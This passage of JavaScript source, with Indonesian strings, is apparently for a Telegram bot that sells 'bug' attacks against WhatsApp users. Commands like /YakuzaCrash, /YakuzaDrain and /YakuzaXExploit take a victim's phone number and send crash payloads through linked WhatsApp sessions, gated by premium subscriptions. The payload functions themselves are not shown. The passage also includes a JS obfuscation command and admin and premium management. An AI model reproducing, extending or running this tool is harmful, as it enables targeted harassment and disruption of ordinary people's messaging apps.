┃│𝙿𝚁𝙾𝚂𝙴𝚂 : [██████████] 100%
┃╰────────────────
╰━━━━━━━━━━━━━━━━━━━
\`\`\`
`,
      {
        chat_id: chatId,
        message_id: sentMessage.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝐒𝐲𝐬𝐭𝐞𝐦°𝐀𝐭𝐭𝐚𝐜𝐤", url: `https://wa.me/${formattedNumber}` }],
          ],
        },
      }
    );

    console.log("PROSES MENGIRIM BUG");
      await function01(sock, target);
      await new Promise((resolve) => setTimeout(resolve, 2500));
    console.log("SUKSES MENGIRIM BUG");

  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});

bot.onText(/\/YakuzaXExploit\s(.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();

  if (
    !premiumUsers.some(
      (user) => user.id === senderId && new Date(user.expiresAt) > new Date()
    )
  ) {
    return bot.sendPhoto(chatId, randomImage, {
      caption: "❌ Sorry you don't have access to use this command yet..",
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "𝐎𝐰𝐧𝐞𝐫𝐬°𝐒𝐲𝐬𝐭𝐞𝐦", url: "https://t.me/kiuchan11" }]],
      },
    });
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada sender di WhatsApp. Silakan hubungkan bot terlebih dahulu Format: /connect 62xxx"
      );
    }

    const sentMessage = await bot.sendPhoto(
      chatId,
      "https://files.catbox.moe/zr7pf5.jpg",
      {
        caption: `
\`\`\`
╭━━『 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 』
┃╭────────────────
┃│𝙿𝙴𝙽𝙶𝙸𝚁𝙸𝙼 : ${chatId}
┃│𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
┃│𝚂𝚃𝙰𝚃𝚄𝚂 : 𝙿𝚁𝙾𝚂𝙴𝚂 ⏳
┃│𝙿𝚁𝙾𝚂𝙴𝚂 : [░░░░░░░░░░] 0%
┃╰────────────────
╰━━━━━━━━━━━━━━━━━━━
\`\`\`
`,
        parse_mode: "Markdown",
      }
    );

    const progressStages = [
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [███░░░░░░░] 30%", delay: 200 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█████░░░░░] 50%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [███████░░░] 70%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█████████░] 90%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [██████████] 100%\n✅ 𝙱𝚄𝙶 𝚂𝚄𝙺𝚂𝙴𝚂🎉", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `
\`\`\`
──────────────────────────
 ❏ 𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
 ❏ 𝙸𝙽𝙵𝙾 : Proses Tahap 2 ... 🔃
 ${stage.text}
\`\`\`
`,
        {
          chat_id: chatId,
          message_id: sentMessage.message_id,
          parse_mode: "Markdown",
        }
      );
    }
    
    await bot.editMessageCaption(
      `
\`\`\`
╭━━『 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 』
┃╭────────────────
┃│𝙿𝙴𝙽𝙶𝙸𝚁𝙸𝙼 : ${chatId}
┃│𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
┃│𝚃𝙾𝚃𝙰𝙻 𝙱𝙾𝚃 : ${sessions.size}
┃│𝚂𝚃𝙰𝚃𝚄𝚂 : 𝙳𝙾𝙽𝙴 ✅
┃│𝙿𝚁𝙾𝚂𝙴𝚂 : [██████████] 100%
┃╰────────────────
╰━━━━━━━━━━━━━━━━━━━
\`\`\`
`,
      {
        chat_id: chatId,
        message_id: sentMessage.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝐒𝐲𝐬𝐭𝐞𝐦°𝐀𝐭𝐭𝐚𝐜𝐤", url: `https://wa.me/${formattedNumber}` }],
          ],
        },
      }
    );

    console.log("PROSES MENGIRIM BUG");
      await function01(sock, target);
      await new Promise((resolve) => setTimeout(resolve, 2500));
    console.log("SUKSES MENGIRIM BUG");

  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});

bot.onText(/\/YakuzaCrash\s(.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();

  if (
    !premiumUsers.some(
      (user) => user.id === senderId && new Date(user.expiresAt) > new Date()
    )
  ) {
    return bot.sendPhoto(chatId, randomImage, {
      caption: "❌ Sorry you don't have access to use this command yet..",
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "𝐎𝐰𝐧𝐞𝐫𝐬°𝐒𝐲𝐬𝐭𝐞𝐦", url: "https://t.me/kiuchan11" }]],
      },
    });
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada sender di WhatsApp. Silakan hubungkan bot terlebih dahulu Format: /connect 62xxx"
      );
    }

    const sentMessage = await bot.sendPhoto(
      chatId,
      "https://files.catbox.moe/zr7pf5.jpg",
      {
        caption: `
\`\`\`
╭━━『 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 』
┃╭────────────────
┃│𝙿𝙴𝙽𝙶𝙸𝚁𝙸𝙼 : ${chatId}
┃│𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
┃│𝚂𝚃𝙰𝚃𝚄𝚂 : 𝙿𝚁𝙾𝚂𝙴𝚂 ⏳
┃│𝙿𝚁𝙾𝚂𝙴𝚂 : [░░░░░░░░░░] 0%
┃╰────────────────
╰━━━━━━━━━━━━━━━━━━━
\`\`\`
`,
        parse_mode: "Markdown",
      }
    );

    const progressStages = [
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [███░░░░░░░] 30%", delay: 200 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█████░░░░░] 50%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [███████░░░] 70%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█████████░] 90%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [██████████] 100%\n✅ 𝙱𝚄𝙶 𝚂𝚄𝙺𝚂𝙴𝚂🎉", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `
\`\`\`
──────────────────────────
 ❏ 𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
 ❏ 𝙸𝙽𝙵𝙾 : Proses Tahap 2 ... 🔃
 ${stage.text}
\`\`\`
`,
        {
          chat_id: chatId,
          message_id: sentMessage.message_id,
          parse_mode: "Markdown",
        }
      );
    }
    
    await bot.editMessageCaption(
      `
\`\`\`
╭━━『 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 』
┃╭────────────────
┃│𝙿𝙴𝙽𝙶𝙸𝚁𝙸𝙼 : ${chatId}
┃│𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
┃│𝚃𝙾𝚃𝙰𝙻 𝙱𝙾𝚃 : ${sessions.size}
┃│𝚂𝚃𝙰𝚃𝚄𝚂 : 𝙳𝙾𝙽𝙴 ✅
┃│𝙿𝚁𝙾𝚂𝙴𝚂 : [██████████] 100%
┃╰────────────────
╰━━━━━━━━━━━━━━━━━━━
\`\`\`
`,
      {
        chat_id: chatId,
        message_id: sentMessage.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝐒𝐲𝐬𝐭𝐞𝐦°𝐀𝐭𝐭𝐚𝐜𝐤", url: `https://wa.me/${formattedNumber}` }],
          ],
        },
      }
    );

    console.log("PROSES MENGIRIM BUG");
      await function02(sock, target);
      await new Promise((resolve) => setTimeout(resolve, 2500));
    console.log("SUKSES MENGIRIM BUG");

  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});

bot.onText(/\/YakuzaAnonimous\s(.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();

  if (
    !premiumUsers.some(
      (user) => user.id === senderId && new Date(user.expiresAt) > new Date()
    )
  ) {
    return bot.sendPhoto(chatId, randomImage, {
      caption: "❌ Sorry you don't have access to use this command yet..",
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "𝐎𝐰𝐧𝐞𝐫𝐬°𝐒𝐲𝐬𝐭𝐞𝐦", url: "https://t.me/kiuchan11" }]],
      },
    });
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada sender di WhatsApp. Silakan hubungkan bot terlebih dahulu Format: /connect 62xxx"
      );
    }

    const sentMessage = await bot.sendPhoto(
      chatId,
      "https://files.catbox.moe/zr7pf5.jpg",
      {
        caption: `
\`\`\`
╭━━『 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 』
┃╭────────────────
┃│𝙿𝙴𝙽𝙶𝙸𝚁𝙸𝙼 : ${chatId}
┃│𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
┃│𝚂𝚃𝙰𝚃𝚄𝚂 : 𝙿𝚁𝙾𝚂𝙴𝚂 ⏳
┃│𝙿𝚁𝙾𝚂𝙴𝚂 : [░░░░░░░░░░] 0%
┃╰────────────────
╰━━━━━━━━━━━━━━━━━━━
\`\`\`
`,
        parse_mode: "Markdown",
      }
    );

    const progressStages = [
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [███░░░░░░░] 30%", delay: 200 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█████░░░░░] 50%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [███████░░░] 70%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█████████░] 90%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [██████████] 100%\n✅ 𝙱𝚄𝙶 𝚂𝚄𝙺𝚂𝙴𝚂🎉", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `
\`\`\`
──────────────────────────
 ❏ 𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
 ❏ 𝙸𝙽𝙵𝙾 : Proses Tahap 2 ... 🔃
 ${stage.text}
\`\`\`
`,
        {
          chat_id: chatId,
          message_id: sentMessage.message_id,
          parse_mode: "Markdown",
        }
      );
    }
    
    await bot.editMessageCaption(
      `
\`\`\`
╭━━『 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 』
┃╭────────────────
┃│𝙿𝙴𝙽𝙶𝙸𝚁𝙸𝙼 : ${chatId}
┃│𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
┃│𝚃𝙾𝚃𝙰𝙻 𝙱𝙾𝚃 : ${sessions.size}
┃│𝚂𝚃𝙰𝚃𝚄𝚂 : 𝙳𝙾𝙽𝙴 ✅
┃│𝙿𝚁𝙾𝚂𝙴𝚂 : [██████████] 100%
┃╰────────────────
╰━━━━━━━━━━━━━━━━━━━
\`\`\`
`,
      {
        chat_id: chatId,
        message_id: sentMessage.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝐒𝐲𝐬𝐭𝐞𝐦°𝐀𝐭𝐭𝐚𝐜𝐤", url: `https://wa.me/${formattedNumber}` }],
          ],
        },
      }
    );

    console.log("PROSES MENGIRIM BUG");
      await function03(sock, target);
      await new Promise((resolve) => setTimeout(resolve, 2500));
    console.log("SUKSES MENGIRIM BUG");

  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});

bot.onText(/\/YakuzaDrain\s(.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const target = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();

  if (
    !premiumUsers.some(
      (user) => user.id === senderId && new Date(user.expiresAt) > new Date()
    )
  ) {
    return bot.sendPhoto(chatId, randomImage, {
      caption: "❌ Sorry you don't have access to use this command yet..",
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[{ text: "𝐎𝐰𝐧𝐞𝐫𝐬°𝐒𝐲𝐬𝐭𝐞𝐦", url: "https://t.me/kiuchan11" }]],
      },
    });
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada sender di WhatsApp. Silakan hubungkan bot terlebih dahulu Format: /connect 62xxx"
      );
    }

    const sentMessage = await bot.sendPhoto(
      chatId,
      "https://files.catbox.moe/zr7pf5.jpg",
      {
        caption: `
\`\`\`
╭━━『 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 』
┃╭────────────────
┃│𝙿𝙴𝙽𝙶𝙸𝚁𝙸𝙼 : ${chatId}
┃│𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
┃│𝚂𝚃𝙰𝚃𝚄𝚂 : 𝙿𝚁𝙾𝚂𝙴𝚂 ⏳
┃│𝙿𝚁𝙾𝚂𝙴𝚂 : [░░░░░░░░░░] 0%
┃╰────────────────
╰━━━━━━━━━━━━━━━━━━━
\`\`\`
`,
        parse_mode: "Markdown",
      }
    );

    const progressStages = [
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█░░░░░░░░░] 10%", delay: 200 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [███░░░░░░░] 30%", delay: 200 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█████░░░░░] 50%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [███████░░░] 70%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [█████████░] 90%", delay: 100 },
      { text: "❏ 𝙿𝚁𝙾𝚂𝙴𝚂 : [██████████] 100%\n✅ 𝙱𝚄𝙶 𝚂𝚄𝙺𝚂𝙴𝚂🎉", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `
\`\`\`
──────────────────────────
 ❏ 𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
 ❏ 𝙸𝙽𝙵𝙾 : Proses Tahap 2 ... 🔃
 ${stage.text}
\`\`\`
`,
        {
          chat_id: chatId,
          message_id: sentMessage.message_id,
          parse_mode: "Markdown",
        }
      );
    }
    
    await bot.editMessageCaption(
      `
\`\`\`
╭━━『 𝐍𝐎𝐓𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 』
┃╭────────────────
┃│𝙿𝙴𝙽𝙶𝙸𝚁𝙸𝙼 : ${chatId}
┃│𝚃𝙰𝚁𝙶𝙴𝚃 : ${formattedNumber}
┃│𝚃𝙾𝚃𝙰𝙻 𝙱𝙾𝚃 : ${sessions.size}
┃│𝚂𝚃𝙰𝚃𝚄𝚂 : 𝙳𝙾𝙽𝙴 ✅
┃│𝙿𝚁𝙾𝚂𝙴𝚂 : [██████████] 100%
┃╰────────────────
╰━━━━━━━━━━━━━━━━━━━
\`\`\`
`,
      {
        chat_id: chatId,
        message_id: sentMessage.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝐒𝐲𝐬𝐭𝐞𝐦°𝐀𝐭𝐭𝐚𝐜𝐤", url: `https://wa.me/${formattedNumber}` }],
          ],
        },
      }
    );

    console.log("PROSES MENGIRIM BUG");
      await function03(sock, target);
      await new Promise((resolve) => setTimeout(resolve, 2500));
    console.log("SUKSES MENGIRIM BUG");

  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});
// [ END CASE BUGS ]

//=====================================
bot.onText(/\/encrypt/, async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const userId = msg.from.id.toString();

  if (!msg.reply_to_message || !msg.reply_to_message.document) {
    return bot.sendMessage(
      chatId,
      "❌ *Error:* Balas file .js dengan `/encrypt`!",
      { parse_mode: "Markdown" }
    );
  }

  const file = msg.reply_to_message.document;
  if (!file.file_name.endsWith(".js")) {
    return bot.sendMessage(
      chatId,
      "❌ *Error:* Hanya file .js yang didukung!",
      { parse_mode: "Markdown" }
    );
  }

  const encryptedPath = path.join(__dirname, `𝑷𝒖𝒕𝑿𝒏𝒆𝒌𝒐𝒑𝒐𝒊-Encrypt-${file.file_name}`);

  try {
    const progressMessage = await bot.sendMessage(
      chatId,
      "⏳ Memulai proses Encrypt..."
    );

    await updateProgress(bot, chatId, progressMessage, 10, "Mengunduh File");

    const fileData = await bot.getFile(file.file_id);
    const fileUrl = `https://api.telegram.org/file/bot${BOT_TOKEN}/${fileData.file_path}`;
    const response = await axios.get(fileUrl, { responseType: "arraybuffer" });
    let fileContent = response.data.toString("utf-8");

    await updateProgress(bot, chatId, progressMessage, 20, "Mengunduh Selesai");

    try {
      new Function(fileContent);
    } catch (syntaxError) {
      throw new Error(`Kode awal tidak valid: ${syntaxError.message}`);
    }

    await updateProgress(
      bot,
      chatId,
      progressMessage,
      40,
      "Inisialisasi Enkripsi"
    );

    const obfuscated = await JsConfuser.obfuscate(
      fileContent,
      getObfuscationConfig()
    );
    let obfuscatedCode = obfuscated.code || obfuscated;

    if (typeof obfuscatedCode !== "string") {
      throw new Error("Hasil obfuscation bukan string");
    }

    try {
      new Function(obfuscatedCode);
    } catch (postObfuscationError) {
      throw new Error(
        `Hasil obfuscation tidak valid: ${postObfuscationError.message}`
      );
    }

    await updateProgress(
      bot,
      chatId,
      progressMessage,
      80,
      "Finalisasi Enkripsi"
    );

    await fs.promises.writeFile(encryptedPath, obfuscatedCode);

    await bot.sendDocument(chatId, encryptedPath, {
      caption: "✅ Sukes Ecnrypt",
      parse_mode: "Markdown",
    });

    await updateProgress(
      bot,
      chatId,
      progressMessage,
      100,
      "𝑷𝒖𝒕𝑿𝒏𝒆𝒌𝒐𝒑𝒐𝒊 Selesai"
    );

    try {
      await fs.promises.access(encryptedPath);
      await fs.promises.unlink(encryptedPath);
    } catch (err) {
      console.error("Gagal menghapus file:", err.message);
    }
  } catch (error) {
    await bot.sendMessage(
      chatId,
      `❌ *Kesalahan:* ${
        error.message || "Tidak diketahui"
      }\n_Coba lagi dengan kode Javascript yang valid!_`,
      { parse_mode: "Markdown" }
    );

    try {
      await fs.promises.access(encryptedPath);
      await fs.promises.unlink(encryptedPath);
    } catch (err) {
      console.error("Gagal menghapus file:", err.message);
    }
  }
});

//=======PAIRING=======//
bot.onText(/\/connect (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  if (!adminUsers.includes(msg.from.id) && !isOwner(msg.from.id)) {
    return bot.sendMessage(
      chatId,
      "```❌ *Akses Ditolak*\nAnda tidak memiliki izin untuk menggunakan command ini.```",
      { parse_mode: "Markdown" }
    );
  }
  const botNumber = match[1].replace(/[^0-9]/g, "");

  try {
    await connectToWhatsApp(botNumber, chatId);
  } catch (error) {
    console.error("Error in addsender:", error);
    bot.sendMessage(
      chatId,
      "Terjadi kesalahan saat menghubungkan ke WhatsApp. Silakan coba lagi."
    );
  }
});

const moment = require("moment");

bot.onText(/\/addprem(?:\s(.+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  if (!isOwner(senderId) && !adminUsers.includes(senderId)) {
    return bot.sendMessage(
      chatId,
      "❌ You are not authorized to add premium users."
    );
  }

  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      "❌ Missing input. Please provide a user ID and duration. Example: /addprem 1234455667 30d."
    );
  }

  const args = match[1].split(" ");
  if (args.length < 2) {
    return bot.sendMessage(
      chatId,
      "❌ Missing input. Please specify a duration. Example: /addprem 1234455667 30d."
    );
  }

  const userId = parseInt(args[0].replace(/[^0-9]/g, ""));
  const duration = args[1];

  if (!/^\d+$/.test(userId)) {
    return bot.sendMessage(
      chatId,
      "❌ Invalid input. User ID must be a number. Example: /addprem 1234455667 30d."
    );
  }

  if (!/^\d+[dhm]$/.test(duration)) {
    return bot.sendMessage(
      chatId,
      "❌ Invalid duration format. Use numbers followed by d (days), h (hours), or m (minutes). Example: 30d."
    );
  }

  const now = moment();
  const expirationDate = moment().add(
    parseInt(duration),
    duration.slice(-1) === "d"
      ? "days"
      : duration.slice(-1) === "h"
      ? "hours"
      : "minutes"
  );

  if (!premiumUsers.find((user) => user.id === userId)) {
    premiumUsers.push({ id: userId, expiresAt: expirationDate.toISOString() });
    savePremiumUsers();
    console.log(
      `${senderId} added ${userId} to premium until ${expirationDate.format(
        "YYYY-MM-DD HH:mm:ss"
      )}`
    );
    bot.sendMessage(
      chatId,
      `✅ User ${userId} has been added to the premium list until ${expirationDate.format(
        "YYYY-MM-DD HH:mm:ss"
      )}.`
    );
  } else {
    const existingUser = premiumUsers.find((user) => user.id === userId);
    existingUser.expiresAt = expirationDate.toISOString(); 
    savePremiumUsers();
    bot.sendMessage(
      chatId,
      `✅ User ${userId} is already a premium user. Expiration extended until ${expirationDate.format(
        "YYYY-MM-DD HH:mm:ss"
      )}.`
    );
  }
});

bot.onText(/\/listprem/, (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  if (!isOwner(senderId) && !adminUsers.includes(senderId)) {
    return bot.sendMessage(
      chatId,
      "❌ You are not authorized to view the premium list."
    );
  }

  if (premiumUsers.length === 0) {
    return bot.sendMessage(chatId, "📌 No premium users found.");
  }

  let message = "```ＬＩＳＴ ＰＲＥＭＩＵＭ\n\n```";
  premiumUsers.forEach((user, index) => {
    const expiresAt = moment(user.expiresAt).format("YYYY-MM-DD HH:mm:ss");
    message += `${index + 1}. ID: \`${
      user.id
    }\`\n   Expiration: ${expiresAt}\n\n`;
  });

  bot.sendMessage(chatId, message, { parse_mode: "Markdown" });
});
//=====================================
bot.onText(/\/addadmin(?:\s(.+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  if (!isOwner(senderId)) {
    return bot.sendMessage(
      chatId,
      "⚠️ *Akses Ditolak*\nAnda tidak memiliki izin untuk menggunakan command ini.",
      { parse_mode: "Markdown" }
    );
  }

  if (!match || !match[1]) {
    return bot.sendMessage(
      chatId,
      "❌ Missing input. Please provide a user ID. Example: /addadmin 1234455667."
    );
  }

  const userId = parseInt(match[1].replace(/[^0-9]/g, ""));
  if (!/^\d+$/.test(userId)) {
    return bot.sendMessage(
      chatId,
      "❌ Invalid input. Example: /addadmin 1234455667."
    );
  }

  if (!adminUsers.includes(userId)) {
    adminUsers.push(userId);
    saveAdminUsers();
    console.log(`${senderId} Added ${userId} To Admin`);
    bot.sendMessage(chatId, `✅ User ${userId} has been added as an admin.`);
  } else {
    bot.sendMessage(chatId, `❌ User ${userId} is already an admin.`);
  }
});

bot.onText(/\/delprem(?:\s(\d+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  if (!isOwner(senderId) && !adminUsers.includes(senderId)) {
    return bot.sendMessage(
      chatId,
      "❌ You are not authorized to remove premium users."
    );
  }

  if (!match[1]) {
    return bot.sendMessage(
      chatId,
      "❌ Please provide a user ID. Example: /delprem 1234455667"
    );
  }

  const userId = parseInt(match[1]);

  if (isNaN(userId)) {
    return bot.sendMessage(
      chatId,
      "❌ Invalid input. User ID must be a number."
    );
  }

  const index = premiumUsers.findIndex((user) => user.id === userId);
  if (index === -1) {
    return bot.sendMessage(
      chatId,
      `❌ User ${userId} is not in the premium list.`
    );
  }

  premiumUsers.splice(index, 1);
  savePremiumUsers();
  bot.sendMessage(
    chatId,
    `✅ User ${userId} has been removed from the premium list.`
  );
});

bot.onText(/\/deladmin(?:\s(\d+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  if (!isOwner(senderId)) {
    return bot.sendMessage(
      chatId,
      "⚠️ *Akses Ditolak*\nAnda tidak memiliki izin untuk menggunakan command ini.",
      { parse_mode: "Markdown" }
    );
  }

  if (!match || !match[1]) {
    return bot.sendMessage(
      chatId,
      "❌ Missing input. Please provide a user ID. Example: /deladmin 1234455667."
    );
  }

  const userId = parseInt(match[1].replace(/[^0-9]/g, ""));
  if (!/^\d+$/.test(userId)) {
    return bot.sendMessage(
      chatId,
      "❌ Invalid input. Example: /deladmin 1234455667."
    );
  }

  const adminIndex = adminUsers.indexOf(userId);
  if (adminIndex !== -1) {
    adminUsers.splice(adminIndex, 1);
    saveAdminUsers();
    console.log(`${senderId} Removed ${userId} From Admin`);
    bot.sendMessage(chatId, `✅ User ${userId} has been removed from admin.`);
  } else {
    bot.sendMessage(chatId, `❌ User ${userId} is not an admin.`);
  }
});
